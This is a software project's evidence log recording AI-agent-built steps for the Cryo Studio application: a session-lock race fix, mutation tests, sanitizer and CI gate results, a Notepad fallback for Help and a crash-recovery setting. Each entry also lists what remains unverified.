| Recover does not set the recovered-from path | recover binding | `FAIL: recover binding: the recovered-from path is the meta's originalPath (Save As default)` |
| Recover without `adoptCandidate` | recover binding | `FAIL: recover binding: R's autosave is now the candidate's, and R's previous autosave is gone` |
| Recover without `releaseAllCandidates` | recover binding | `FAIL: recover binding: the other candidates were released (another session is offered them)` |
| a failed load marks the design and clears the path first | recover binding | `FAIL: recover binding: an autosave that does not load fails with today's text and changes nothing: ...` |
| another error text for an unreadable autosave | recover binding | `FAIL: recover binding: an unreadable autosave fails with today's text and changes nothing: Recover failed: ...` |
| the delete hook not called after the meta | delete order | `FAIL: delete order: discardOwnAutosave deletes the autosave, then the meta, and keeps the lock` |
| `O_CLOEXEC` removed from the starting open (own lock) | POSIX lock | `FAIL: cloexec: the descriptor holding this session's lock has FD_CLOEXEC` |
| `O_CLOEXEC` removed from `acquire` (a candidate's lock) | POSIX lock | `FAIL: cloexec: the descriptor holding a candidate's lock has FD_CLOEXEC` |
| inode check replaced by "the name is a regular file" (the reviewer's M2) | POSIX lock | `FAIL: inode, start: a lock file replaced before the flock is not reported as taken; the session does not run on the unlinked file`, `FAIL: inode, scan: a lock replaced before the flock and held elsewhere is not taken`, `FAIL: inode, scan: nothing of another session is deleted` |
| B1 removed: `start()` locks `session-<id>.lock` directly | start race | `FAIL: start race: a scan between a session's create and its flock leaves the fresh lock alone and the start succeeds: the session lock .../session-<id>.lock is held by another process` |
| B1 (review fix): `rename` in place of `link`, which replaces a held session lock | name taken | `FAIL: name taken: the start fails with Busy: `, `FAIL: name taken: the held session's lock file was not replaced (same inode)` |
| B1 age condition removed | start race, leftovers | `FAIL: leftovers: a young starting-* file is left alone (a start in progress)` |
| B1 leftovers never deleted | leftovers | `FAIL: leftovers: an old starting-* file whose flock is free is deleted` |
| B1 a starting leftover blocks the session of its id | leftovers | `FAIL: leftovers: a starting-* file is never offered and does not hide the real session of the same id` |
| B2 removed: no delete at a clean due check | stale, tick binding | `FAIL: stale: a due check back at the saved state deletes the autosave and its meta; the lock stays` |
| B2 (a): the last key kept after that delete | stale | `FAIL: stale: the same state as the deleted autosave is written again (the last key is forgotten)` |
| B2 (b): the delete runs before the `Busy` check | stale | `FAIL: stale: the next due check after the write deletes it` |
| B2 (b): the delete drains (waits) before the `Busy` check | stale | `FAIL: stale: a due check during a write in flight neither deletes nor waits for the write` |

m5 had two halves in the reviewer's script: a lifecycle hook fired, and `markDocumentSaved`. In the moved function only the second can be written. `tickWindowAutosave` receives no `DocumentSession` and so has no hook list to fire, and the shell's `autosaveTick` does nothing after the call. The tick binding still registers recording hooks on a `DocumentSession` and checks the log, as the task asks.

**The race program (B1).** The reviewer's `demo/race_start_scan.cpp` was copied to `/home/jiachengliu/cryo-baseline/w29/scratch/race/` and built against this branch's objects (`document_session.cpp.o`, `window_startup.cpp.o`, `plate_import.cpp.o` and `export_write.cpp.o` of the test target, and the build's libraries). It was run for 30 s:

- after (rerun on `fdebacfd`, the program relinked against its objects): `B: scans=392233 candidates=0` and `A: starts=3080 startFailures=0 lostOwnFiles=0 lastError=`. The first run on `fd9c293f` printed `B: scans=394460 candidates=0` and `A: starts=3034 startFailures=0 lostOwnFiles=0 lastError=`.
- before, the reviewer's 1A.4 binary on this machine the same afternoon: `B: scans=449511 candidates=0` and `A: starts=3112 startFailures=13 lostOwnFiles=0 lastError=the session lock .../session-3022184-1795640724117.lock is held by another process`

**Stability.**

- `cryostudio_document_session_test`, 200 runs at 16 in parallel (`stress.sh`, with the validation folder of this worktree): `200 0`, so 200 of 200 exit 0, in 52 s.
- ThreadSanitizer: the reviewer's recipe. `document_session.cpp`, the test, `window_startup.cpp`, `plate_import.cpp`, `export_write.cpp` and `libs/app/src/project_file_io.cpp` were compiled with `-fsanitize=thread -O1 -g` and linked with the build's libraries, which are not instrumented. On this kernel the binary stops with `FATAL: ThreadSanitizer: unexpected memory mapping` unless it runs under `setarch $(uname -m) -R`. With that: 20 runs at 10 in parallel, `20 0`, and no `WARNING: ThreadSanitizer` in any log.

**Review fixes (`fdebacfd`).** Finding 1: `acquireNew` put the starting file into place with `rename`, which replaces an existing `session-<id>.lock`. It now uses `link` then `unlink`, and `EEXIST` is `Busy`. The case `name taken` plants a held `session-<id>.lock` of the same id from the lock hook and asserts that the start fails with Busy, that the held file keeps its inode, and that no `starting-*` file remains. The `cloexec` case now finds the descriptor by device and inode, because `/proc/self/fd` names a linked file by the name it was opened with. Finding 2 is the correction of the mutation-log paragraph above (six rows, not three). B2 (b): the queued state shares the in-flight check (`s.queued.has_value() || s.inFlight`) and is not held separately by a case. The stability runs were repeated on `fdebacfd`: `cryostudio_document_session_test` 200 runs at 16 in parallel, `200 0`; ThreadSanitizer (the objects of `document_session.cpp` and the test recompiled) 20 runs at 10 in parallel, `20 0`, no `WARNING: ThreadSanitizer`.

**Gates on `fdebacfd`** (code commit; the evidence commit after it changes only docs): `gates.sh <worktree> native`: `native build OK`, `100% tests passed, 0 tests failed out of 275`, `native ctest gate PASSED`. `wincross.sh <worktree>`: `wincross compile check PASSED`.

**Gates on `fd9c293f`** (the first code commit).

- `gates.sh <worktree> native`: `native build OK`, `100% tests passed, 0 tests failed out of 275`, `native ctest gate PASSED`. The build log has no warning. `cryostudio::document_session` passed in 3.84 s.
- `wincross.sh <worktree>`: `wincross compile check PASSED`.
- Web gate: not run. Nothing under `src/`, `validation/`, `scripts/` or the package files changed (ruling 47).

**Not verified.**

- Every `_WIN32` branch, which is only compiled here: the lock by `CreateFileW` (unchanged), B3's skipped entry, and B4's dialog default.
- B3 on POSIX cannot throw, so the per-entry `try` is not executed by any case.
- The recovery prompt, the recovered title and the Save As default in a real window, on either platform.
- The start race on Windows, which by reading cannot happen there (one `CreateFileW` creates and locks).
- The 60 s age of a starting leftover against a clock that steps. A file time in the future reads as young and is kept until it is 60 s old.
- The test cases of `posixLockDetails` on a POSIX system other than Linux. The O_CLOEXEC case reads `/proc` and is Linux only.

**[F]'s fixes before the merge (`b0363fbd`).** The second review approved the step with three notes, and [F] applied all three on this branch (handoff rule S15).

- `acquireNew` fell back to `rename` for every `link` failure other than `EEXIST`. `rename` replaces an existing name, so on `EMLINK`, `ENOSPC`, `EIO`, `EACCES` or `EROFS`, where hard links are supported and the call failed for another reason, a held `session-<id>.lock` of the same id could have been replaced (it needs a collision of ids as well). The fallback now runs only for `EPERM`, which is what `link(2)` reports for a filesystem without hard links, and for `EOPNOTSUPP`, `ENOTSUP` and `ENOSYS`. Any other failure removes the starting file and fails the start with the error's text; the shell then shows its one banner and autosave is off for that session, as for any lock that cannot be taken.
- Comments in `document_session.cpp` and `.hpp` that still said the starting name is renamed now say it is linked and removed.
- The sub-bullet above on leftovers named "the create and the rename"; it now names the link, and the case of a crash between the link and the unlink. In that case `starting-<id>.lock` and `session-<id>.lock` are two names of one inode. By reading: a later scan takes the session name's lock, finds no autosave, deletes that name and lets the lock go; the starting name is deleted in the same scan if it is 60 s old, and by a later one if it is younger. (Had the `unlink` failed in a session that lived on, wrote an autosave and then crashed, the scan would hold that candidate's lock through the session name, read the starting name as held and leave it until the candidate is let go.) The case "leftovers" plants a starting file with the id of a real crashed session, but as a separate file, not as a second name of one inode; the two-names case itself is not executed.
- One paragraph of `docs/RELEASE-NOTES.md` is re-wrapped to 100 columns.
- The merge of `2a180c47` from the P6 branch brings one wrapped line of the recent-list test (P6's review note).

**Gates on `b0363fbd`** (the branch head with the P6 line wrap merged in; the commit after it changes only this file): `gates.sh <worktree> native`: `native build OK, 100% tests passed, 0 tests failed out of 275, native ctest gate PASSED`. `wincross.sh <worktree>`: `wincross compile check PASSED`. `cryostudio::document_session` and `gpu::window_lifecycle` were also run alone after the rebuild: `100% tests passed, 0 tests failed out of 2`.

**Not verified, added by this fix.** The `rename` fallback and the new failure branch beside it are read, not run: no filesystem without hard links is at hand, and no case makes `link` fail with another error. A case that made the folder read-only between the create and the link would run the failure branch, but `rename` fails there too, so it would not tell the new code from the old; none was added. The stability runs (200 runs, ThreadSanitizer) and the race program were made on `fdebacfd` and not repeated on `b0363fbd`; the normal path, where `link` succeeds, is unchanged by it.

### Wave 29 merged (2026-11-25, Linux aarch64)

Merged into the integration branch: platform step P6 (PR #171) and step 1A.8 (PR #172), both defined by ruling 59 and built here, one after the other on one lane. Ruling 60 accepts them. Their own entries are above; this one holds the gates on the merged tree, what [F] did before the merge, and what is still owed.

Gates, Linux aarch64, GCC 13 (304 tests registered; the 29 `spirv_current::*` tests are disabled on Linux, so 275 run):

| Tree | Native | Cross-compile | Web |
|---|---|---|---|
| P6 code `b363fd4e` | `100% tests passed, 0 tests failed out of 275` | `wincross compile check PASSED` | not run (ruling 47) |
| 1A.8 code, first round `fd9c293f` | `100% tests passed, 0 tests failed out of 275` | `wincross compile check PASSED` | not run (ruling 47) |
| 1A.8 code after the first review `fdebacfd` | `100% tests passed, 0 tests failed out of 275` | `wincross compile check PASSED` | not run (ruling 47) |
| 1A.8 with [F]'s fix and the P6 line wrap `b0363fbd` | `100% tests passed, 0 tests failed out of 275` | `wincross compile check PASSED` | not run (ruling 47) |
| Merged tree `c220d974` | `100% tests passed, 0 tests failed out of 275` | `wincross compile check PASSED` | not run (ruling 47) |

The P6 head that merged is `2a180c47`, one commit after the code the P6 gates ran on. That commit splits one statement of `document_session_test.cpp` over two lines; the gates on `b0363fbd` and on the merged tree cover it.

Who did what:

- P6: a Sonnet agent built it and an Opus agent at medium effort reviewed it. One round, approved, two notes.
- 1A.8: an Opus agent at high effort built it and a second one, also at high effort, reviewed it. Round 1 asked for two fixes: the starting lock was put into place with `rename`, which replaces a held lock of the same id, and the evidence entry miscounted the mutations that did not build. Round 2 approved with three notes.
- [F] read both diffs against the two task briefs, applied the notes of both reviews on the branches (`2a180c47` on the P6 branch; `b0363fbd` and `e0d850d6` on the 1A.8 branch) and ran the gates again. What [F] checked by reading: `window_app.cpp` does nothing after the tick and keeps only the two log lines of Recover; the clean-check delete in `tick` sits after the return for a queued or running write; `saveFileDialog` uses `toWide`; the session file names and the meta format are unchanged, so a build of 1A.4 and a build of 1A.8 read each other's autosave folders (a 1A.4 build ignores a `starting-*` name, as the 1A.8 entry shows).

For the Windows machine, in the handoff document under "After wave 29":

- `cryostudio::document_session`, `cryostudio::plate_panel_model` and `gpu::window_lifecycle`, each reported by name. This is the first run of P6's three repairs, and the first run on Windows of the 1A.8 cases for the bindings, the delete order and the stale autosave. The cases of `posixLockDetails` do not exist there.
- By hand: the Save As default of a recovered design whose original path has a character outside ASCII, and the autosave folder after an undo back to the saved state.

Not verified here: anything on Windows; the compile of `plate_panel_model_test.cpp` under GCC 16.1; that 60 s a case and 180 s in all are enough on the i9-10900K; the `rename` fallback of the POSIX lock and the failure branch beside it; a crash between the link and the unlink of a starting lock; the skip of an entry whose name cannot be converted; the recovery prompt, the recovered title and the Save As default in a window. The stability runs of 1A.8 (200 runs, ThreadSanitizer, the race program) were made on `fdebacfd` and not repeated on `b0363fbd`.

### Wave 30: base and baseline (2026-12-08, Linux aarch64)

Wave 30 builds the four steps that ruling 61 defines: 1D.11, 1D.12, 1D.13 and 1A.9. They are based on the tip of `preview/plate-lab-redesign`, `b4f1046d`, and not on the integration tip `e1de999e`, which that commit contains. The preview branch holds 18 later commits, 14 by the owner and 4 by Codex (the Plate Lab redesign, the choice of the compute device, the coupling of an active TEC to the channel solves), and a step built on the older tree would have to be merged across them. The wave branch is `agent/e17/wave30`; ruling 61 (m) says why there is no pull request.

Baseline of `b4f1046d` before any change, in a worktree checked out at that commit:

| Gate | Command | Result |
|---|---|---|
| Native | `gates.sh <worktree> native` | `100% tests passed, 0 tests failed out of 282`, total test time 83.31 s |
| Cross-compile | `wincross.sh <worktree>` | `wincross compile check PASSED` |
| Web | not run | this wave changes nothing under `src/`, `validation/`, `scripts/` or the package files (ruling 47) |

311 tests are registered on this tree, 7 more than on the integration tip; the 29 `spirv_current::*` tests are disabled on Linux, so 282 run.

The load on this machine. A process that is not this session's has used about 9.6 of the 20 cores since 2026-09-26: `cryostudio --plate-demo` on a loop fixture, started from the scratch folder of an older session, whose executable has since been deleted. The load average during the baseline was 13 to 20. It is reported to the owner and left alone. Every time this session has written into these records was taken under it, which is one more reason to read those times as upper bounds.

Not verified: anything on Windows; the 18 commits of the preview branch on a GPU other than this machine's; the 29 disabled tests.

### 1D.11 — The 404a template becomes a Uniform template (2026-12-08, Linux aarch64, branch `agent/e17/1d.11-404a-uniform`, IN REVIEW)

Built on `agent/e17/wave30` (`b4f1046d` plus the wave 30 record). Ruling 61 (a) and (b); the measurements behind the choice are ruling 57 and the entry "The 404a request budget, measured". Not executed on Windows.

What changed. `nativePlateTemplateCreationMethod` creates `thermetery-2hp-404a-14900k` (not the `-jet` variant) Uniform, with a notice of ruling 57 (h)'s numbers and the two closing sentences of the Waterblock's notice word for word. `loadPlateDesignPreset` sets, for that id when the method came back Uniform, a voxel size of 0.25 mm and a solid-cell cap of 2,000,000 (two named constants beside the Waterblock's). The comments above the function and in the bath branch say what is true now. No header changed. The second caller of `nativePlateTemplateCreationMethod`, `createColdPlate`, passes only `cold-plate-parallel` and `cold-plate-serpentine` (read at `app_state.cpp`, the `id` ternary before the call), so nothing changes there. The `-jet` variant, the four bath templates, the Waterblock, `PlateCreationPolicy::LegacyUniform` and every solver are untouched, so there is no engine version change and no pinned number moved.

Total-cell cap. The run reports `grid=240x240x32` = 1,843,200 cells, under `MAX_TOTAL_CELLS` of 2,500,000 (`voxelize.hpp`), so no total-cell cap is authored and none was needed.

Tests changed (in scope). `e16_defaults_test.cpp`: the 404a joins `uniformTemplate`, `uniformTemplateVoxel` and `uniformTemplateSolidCap` (0.25 mm; 2,000,000), so the Uniform checks apply to it as created. The new case `404a-explicit-adaptive` loads the template, sets the former policy (Adaptive, 0.25 mm floor, 4 passes, no marking fraction), the fresh voxel size and removes the cap; the policy check, the outcome check and the thin-wall assertion (one `THIN_FEATURE_UNRESOLVED` with "a 2 mm wall" and "spans fewer than 2 cells at a cell size of 2 mm") moved to it unchanged in strength. Two edits that a Uniform flooded-pool run needs, both gated on the case and not loosening any other: the `OuterCHT` audit requirement of the pool checks is waived for a Uniform run (that audit is published by the Adaptive pool engine only; the Uniform run publishes none, its energy balance is still checked at 1e-3), and the Waterblock's explicit-case check for channels is not applied to the 404a case. The Uniform 404a pins the thin-wall result observed at 0.25 mm: no unresolved wall (`unresolved==0`; there is no `THIN_FEATURE_UNRESOLVED` warning at all), as [F] expected. A new block after the loop, run only without arguments, removes the authored cap and asserts the run is refused with an error that contains "solid voxels" (comment: ruling 61 (b), re-pin when the default cap rises in E19). `app_state_test.cpp`: the 404a leaves the list that expects the default Adaptive policy, and a new block checks Uniform, 0.25 mm, no adaptive policy, the exact JSON, the notice text, the cap 2,000,000, no total-cell cap, the solver input, the round trip, and that removing the cap is a plate edit that one undo restores (as the Waterblock's block does). `design_presets_test.cpp` and `solver_thread_test.cpp` load the 404a under `LegacyUniform` (the default argument) and set their own voxel sizes; they assert nothing about the created policy and needed no edit. No other test pins the 404a as created.

Measurements of the template as created (built binary, `cryostudio_e16_defaults_test thermetery-2hp-404a-14900k`, three runs; this machine is shared with a process that is not ours, so times are upper bounds):

| Quantity | Measured | Ruling 57 (h) |
|---|---|---|
| Solid voxels | 1,484,800 | 1,484,800, agrees |
| Grid | 240 x 240 x 32 = 1,843,200 | same box, agrees |
| Wall time of the first run | 22.9 s, 18.3 s, 16.9 s (in the test) | 19 to 28 s, agrees |
| Hottest cell (`Tmax`) | 268.33283625 K | 268.54 K - 0.21 K = 268.33 K, agrees |
| Source mean, peak source temperature | not published: a Uniform flooded-pool result has no `contactSources` (no contact resistance on this plate), so the two numbers of (h) are not read here | not compared |
| Base mean (`TbaseAvg`) | 261.68236 K | not the source mean, not compared |
| Warnings | `FLOODED_CHF_MARGIN` (peak pool flux 100.64% of Zuber CHF); no `E16_RESOLUTION_UNMET`, no `E16_RESOURCE_LIMIT`, no `THIN_FEATURE_UNRESOLVED` | |
| Energy balance | `energyRel=1.4133e-06` | |

With the cap removed: `error=Too many solid voxels`, refused (`default-solid-cap refused=1`). The explicit Adaptive case runs as before: 36,262 cells, 3 levels, `resolution=2` with the reason "Physical refinement request budget exhausted", 20.0 s, one `THIN_FEATURE_UNRESOLVED` for the 2 mm wall, `qualified=1`.

Time of `cryostudio::e16_defaults`: 75.5 s before this change (the built binary of the base, run alone), 90.7 s after (ctest, run alone) and 92.9 s in the full native gate. Its CMake `TIMEOUT` is 900 s: a factor of 9.7 on this machine, over the factor of 3 that triggers a change, so it is unchanged.

Documents. `docs/RELEASE-NOTES.md` has a new entry at the top of "Unreleased"; the 1D.9 entry is not rewritten (the notes do not point forward elsewhere), the new entry says it replaces the exception that one describes. `grep -n -i "404"` over `docs/user/*.md` and `native/apps/cryostudio/README.md` finds nothing about this template, so no guide changes.

Gates, on the committed code `c2312016`: `gates.sh <worktree> native` gave `100% tests passed, 0 tests failed out of 282` and `native ctest gate PASSED`; `wincross.sh <worktree>` gave `wincross compile check PASSED`. The web gate was not run: nothing under `src/`, `validation/`, `scripts/` or the package files changed. The last commit is the docs-only evidence commit.

Not verified: anything on Windows (the test and the notice were not run there; the run time there is unknown); the source mean and source peak of ruling 57 (h) on the Uniform run, which the result does not publish; the "Plate Lab" notice text in a window.

### 1D.13 — Help opens the packaged guide in Notepad (2026-12-08, Linux aarch64, branch `agent/e17/1d.13-help-notepad`, IN REVIEW)

Built: `notepadFallbackParameters(const OpenPlan&, int shellResultCode)` and the constants `kShellNoAssoc` (31) and `kShellAssocIncomplete` (27) in `win32_dialog.hpp/.cpp`, compiled on both platforms. It gives the path in double quotes when the plan is a File, the code is 31 or 27, the file name ends in `.md` or `.txt` (any case) and the path holds no double quote; otherwise nothing. The `_WIN32` `openExternal` calls it after a failed first `ShellExecuteW`, builds `GetSystemDirectoryW + \notepad.exe` (buffer grown when MAX_PATH is too small) and calls `ShellExecuteW(nullptr, L"open", notepad, quoted path, nullptr, SW_SHOWNORMAL)`; a result above 32 is success, anything else returns false so `openHelpLink` goes on to the URL and the Open link window. COM stays initialised around both calls. POSIX is unchanged (a one-line comment at the decision). Comments updated: the "opening links and local files" block of the header and the comment above `openHelpLink` (the only change in `window_app.cpp`). `docs/RELEASE-NOTES.md` has an entry; the cryostudio README does not describe the fallback order, so it is unchanged. No CMake change: `shell32` is linked already and `GetSystemDirectoryW` is in kernel32.

Documentation checked with WebFetch on learn.microsoft.com (2026-12-08): ShellExecuteW returns a value above 32 on success; the failure codes include SE_ERR_NOASSOC ("no application associated with the given file name extension") and SE_ERR_ASSOCINCOMPLETE ("the file name association is incomplete or invalid"); lpParameters is "the parameters to be passed to the application" when lpFile is an executable, in a format the application defines; COM should be initialised first. The page does not print the numeric values 31 and 27, which come from the task and from `shellapi.h` from memory. It does not state a quoting rule for lpParameters; the quoted path is the ordinary command-line form for one argument with spaces, which Notepad parses. GetSystemDirectoryW: returns the length without the null, or the size needed with it when the buffer is too small, and 0 on failure; the path has no trailing backslash.

Commands and results:

| Command | Result |
|---|---|
| `ctest -R help_docs --output-on-failure` (commit `5fa67f13`) | `cryostudio::help_docs ... Passed` |
| `gates.sh <worktree> native` on `5fa67f13` | `100% tests passed, 0 tests failed out of 282`; `native ctest gate PASSED` |
| `wincross.sh <worktree>` on `5fa67f13` | `wincross compile check PASSED` |
| web gate | not run: nothing under `src/`, `validation/`, `scripts/` or the package files changed |

Mutations of the decision, each rebuilt and run with `ctest -R help_docs` (the case that failed):

| Condition removed or changed | First case that failed |
|---|---|
| File-only check removed | "a Url plan gives nothing, code 31" |
| code 31 no longer accepted | "a File .md plan with code 31 gives the quoted path" |
| code 27 no longer accepted | "code 27 (association incomplete) gives the same" |
| any failure code accepted | "a File plan with another code gives nothing, code 0" (and 2, 3, ...) |
| double-quote guard removed | "a path with a double quote gets no fallback" |
| `.md` dropped from the extensions | "a File .md plan with code 31 ...", ".MD is accepted ..." |
| `.txt` dropped | ".txt is accepted", ".TxT is accepted" |
| case folding removed | ".MD is accepted without regard to case", ".TxT is accepted" |
| extension test removed | "no fallback for the name [/opt/x/docs/guide.pdf]" (and `.md.exe`, `.mdx`) |
| test for a name with no dot removed | the test aborts on `substr(npos)` (fails, not a case message) |
| quotes dropped from the text | "a File .md plan with code 31 gives the quoted path" |
| split of the name at the last `/` or `\` removed | no failure: an equivalent change, because a dot in a folder name leaves text with a separator after it, which is never `.md` or `.txt`; the split is kept for clarity |

Not executed on Windows: the act (the second `ShellExecuteW`, the system-folder lookup, the COM scope). The manual check the Windows machine owes: (1) on a PC or user account with no program for `.md`, from a package folder whose path has a space in it (for example `C:\Program Files\Cryo Studio test\`), Help > Getting started guide opens Notepad with `<package>\docs\getting-started.md` and the guide text is readable; Exporting from SolidWorks the same. (2) With a program for `.md` registered, that program opens the guide as before and Notepad does not start. (3) With Notepad removed (Windows 11 optional feature), Help goes on to the GitHub page. How "no program for .md" is checked: `cmd /c assoc .md` prints `No file association found for extension .md` (or names a type whose `cmd /c ftype <type>` prints no command), and the "Open with" page of the file's properties shows no default app; check also that `HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\FileExts\.md\UserChoice` is absent. Which return code the shell gives in that state (31, 27 or another) is part of this check: if it is neither, Notepad does not start and the run shows it.

Not verified here: anything on Windows; the numeric values 31 and 27 against the SDK header. The gate logs are under `.gate-logs/` of the worktree; the last commit on the branch is the docs-only evidence commit.

### 1A.9 — Crash recovery is an option (2026-12-08, Linux aarch64, branch `agent/e17/1a.9-crash-recovery-option`, IN REVIEW)

[F] ruling 61 (j) and (k); the step line in `docs/PLAN-E17-kickoff.md`. Built from `agent/e17/1d.13-help-notepad`. Commits: `af8610bc` (the code, the tests, the window case, README and release note), `b83e2cdd` (cases the first mutation round found missing; the switch off no longer calls `drainWriter` before `stopWorker`, which drops the queued write and joins after the write in flight, so the call was redundant), `927cd363` (two more cases from the second round), `0030813c` (the wincross fix: `(void)path` in the Windows branch of `removeWhileHeld`). The commit after `0030813c` changes only this file. Files changed: `native/apps/cryostudio/document_session.hpp` and `.cpp`, `window_app.cpp`, `tests/document_session_test.cpp`, `window_lifecycle_e2e.cmake`, `CMakeLists.txt` (the comment of the window test's timeout only), `native/apps/cryostudio/README.md`, `docs/RELEASE-NOTES.md`. No contract header ([F]-owned) changed, so E17-F1 gets no row. `crash_handler.cpp`, `native/libs`, `docs/user` and the spec are unchanged.

**The setting.** `loadCrashRecoverySetting(state)` and `saveCrashRecoverySetting(state, on, error)` beside the compute device functions, with `readSmallFile` (limit 16 bytes) and `writeProjectFileAtomic`. The file is `<state>/crash-recovery.txt` and holds `off` or `on`. Only the exact text `off` reads as off; absent, unreadable, too long, `OFF`, `off` with a newline and any other text read as on. An empty state path reads as on and the save is a successful no-op. The save creates a missing state folder and, on POSIX, makes a folder it created owner-only, as the recent list does (a small addition to "the way `saveComputeDeviceId` does it"). Not in the design file or the document key, not undoable.

**`AutosaveSession`.**

- `start(state, now, error, bool crashRecovery = true)`. The default keeps every existing call as it was; no existing case changed for a signature. With `false` the session takes its id and sets `directory()` to `<state>/autosave` and creates nothing. `enabled()` now means "writes": holds its lock and autosaves. New: `crashRecoveryOn()`, `setCrashRecovery(on, now, error)`, `ownFilesMayRemain()`.
- `scan()` runs when the session knows its folder (`directory()` not empty) and has not finished, instead of when it is enabled. A missing folder gives an empty listing and nothing in the scan creates it.
- `tick()` with the session not writing: retries a pending delete if one is due, then returns the new enumerator `AutosaveTickResult::Off` when the option is off in a session with a state folder that has not finished, else `Disabled`. It calls none of the callbacks. No `switch` over `AutosaveTickResult` exists in the tree (grep of `native/`), so no other place needed a case.
- Switching off: `stopWorker()` (drops the queued write, joins after the write in flight), then `removeAllOwnFiles`: the autosave, the meta, then the lock, delete hook steps 1, 2, 3, each checked gone with `symlink_status`. The lock is deleted with the new `SessionLock::removeWhileHeld`, which unlinks (POSIX) or marks for deletion (Windows, `SetFileInformationByHandle`) and releases only when that worked. If the autosave or the meta is still there, the lock is not touched and stays held, so no other instance offers what is left while this session runs (the order "lock last" holds on every retry). Candidates and other sessions' files are not touched: the function names only this session's three paths.
- No `starting-<id>.lock` of this session exists when the option is switched off, by reading `acquireNew`: after a successful `link` it calls `unlink(starting)` before returning `Acquired`, and the `rename` fallback moves the name away. The one exception is an `unlink` that fails there (its result is not checked, as in 1A.8); that name shares the session lock's inode, and a later scan deletes it once it is 60 s old and its flock is free.
- A failed delete: `cleanupPending` is set and retried by `tick()` when `now >= nextCleanup`, then `nextCleanup = now + kRecheckSeconds`; `finish()` tries once more with `final`, which releases and deletes the lock as a clean exit does, whatever is left. Which calls can fail and that none throws, by reading: `std::filesystem::remove(path, error_code&)` and `symlink_status(path, error_code&)` are `noexcept`; `::unlink` and `SetFileInformationByHandle` report by return value; `removeWhileHeld` keeps the lock on failure. The test makes the POSIX failures happen (below); the Windows ones are compiled only.
- Switching on: one more try of a pending delete, then `openWriting` (the old body of `start()`, moved into `Impl`: the folder, owner-only when created, the lock by `acquireNew` on POSIX and `CreateFileW` on Windows, the writer; the first autosave due `kFloorSeconds` after `now`). The id is kept for the session's life; a session whose start failed has none and gets one. A lock still held after a failed delete is kept rather than taken again, and an autosave or meta still on disk is handed to the normal rules (`ownFilesMayExist`), so the next write overwrites it or the clean check deletes it. A folder or lock that cannot be made returns false with `start()`'s text and the session stays without autosave (`Disabled`). No new id is needed: on POSIX a free leftover `session-<id>.lock` cannot exist, because the lock is kept held until its own delete works.
- `finish()` and the destructor keep their meaning. With the option on, `start`, `tick`, `discardOwnAutosave`, `finish` and the lock are unchanged: the 1A.8 starting lock, link, inode check, delete order and clean-check delete are the same code.

**Recover.** `recoverWindowAutosave` loads and marks as today; where it adopted, it now calls `discardCandidate` when `crashRecoveryOn()` is false. A load that fails returns before, so the candidate's files stay.

**The shell (`window_app.cpp`).** At start: `crashRecovery = loadCrashRecoverySetting(state)`, a log line `crash recovery is on`, `crash recovery is off` or `crash recovery is off (no state folder)` (not `crash recovery: …`, because `recovery_clean` forbids the text `recovery:` in stdout), `start(..., crashRecovery)`, and the scan when `directory()` is not empty. `autosaveTick` no longer returns early when autosave is off, so the retry runs; with no state folder the tick returns at its first line. File menu, after **Save As...**: the checkable item `Autosave for crash recovery`, disabled with no state folder, tooltip "On: a copy of a modified design is written to Cryo Studio's state folder about once a minute and offered after a crash. Off: nothing of the open design is written there, and unsaved work is lost in a crash." Choosing it calls the new binding `switchWindowCrashRecovery(autosave, state, on, now)` in `document_session.cpp`, beside `tickWindowAutosave`: it saves the setting, then switches whether the save worked or not, and returns one banner text of up to three lines: `Could not save the crash recovery setting for the next session: …`, `Autosave and recovery are off for this session: …` (a failed switch on, the failed start's banner) and `A crash recovery file of this session could not be deleted yet from <folder>. Cryo Studio keeps trying.` The shell shows it with `showFileError` and logs it. No ImGui call is in `document_session.cpp`.

**The state folder holds no other per-session file.** By reading: `recent.json`, `plate-device.txt` and now `crash-recovery.txt` are shared settings; `imgui.ini` (Windows: `%APPDATA%\CryoStudio\imgui.ini`) holds the window layout, not the design; the crash report is the known exception of ruling 61 (k). Every file of a session is written under `<state>/autosave` (the writer, `adoptCandidate` and the lock), with `writeProjectFileAtomic`'s temporary files beside them.

**New cases in `cryostudio::document_session`** (all through ctest; nothing existing was edited):

- `crashRecoverySetting` (a): absent, `off`, `on`, empty, other text, `OFF`, `off\n`, `offline`, a 4,099-byte file and a folder at the name; save(off) and save(on) round trips; no temporary file; the empty path; a missing state folder created, owner-only.
- `crashRecoveryStartedOff` (b): with no folder and a modified real `AppState`, four due `tickWindowAutosave` calls say `Off`, a tick reads no modified state, key or bytes, the scan finds nothing, and neither the autosave folder nor any file appears; a switch off again reports no delete step; after `finish()` a switch on creates nothing; with no state folder at all a switch on creates no relative `autosave` folder. With a folder holding a crashed session: nothing of this session appears (no lock, no starting lock), the scan offers the crashed one and holds its lock, `readCandidate`, Later and Discard work.
- `crashRecoverySwitchOff` (c, g): the delete hook reports 1, 2, 3 with the files checked inside each step, and after step 2 the lock is still held; nothing of the session is left; three due ticks on a modified design are `Off` with no serialize and no key; a held candidate and a live session's files are byte-for-byte untouched; `finish()` after it leaves nothing of the session, releases the candidate, says `Disabled`, scans nothing and a switch on creates nothing. A write held in flight by the writer hook: the switch waits (a second thread releases it after 300 ms) and no autosave or meta exists afterwards, nor 300 ms later. A queued write: tick then switch at once, 20 times, and after each switch nothing of the session is on disk. Whether a given round found the write still queued or already taken is the writer thread's timing; both paths end with no file, and `stopWorker` is the one call that handles both.
- `crashRecoverySwitchOn` (d): the folder and the lock appear under the same id, owner-only; a second `flock(LOCK_EX|LOCK_NB)` on the lock gives `EWOULDBLOCK`; a real modified `AppState` is `NotDue` at 59.9 s after the switch and written at 60 s; another instance's scan does not offer it; a switch on while on changes nothing; off and on twice leaves exactly one autosave, one lock and one meta.
- `crashRecoveryRecoverOff` (e): with a real `AppState`, a candidate whose autosave does not load fails with today's text and keeps its files and its hold; Recover loads the design, marks it unsaved, clears the path, sets `recoveredFrom` to the meta's original path (non-ASCII), deletes the candidate's files, writes no file of this session, and releases the other candidates with their files byte-for-byte; a later due tick is `Off`.
- `crashRecoveryMenuBinding`: `switchWindowCrashRecovery` writes `off` and `on`; with a folder at `crash-recovery.txt` the save fails, the switch off still happens and the banner says so; with a file at `<state>/autosave` the switch on fails with the failed start's banner, the session stays `Disabled`, and the `AppState` key and modified state never change.
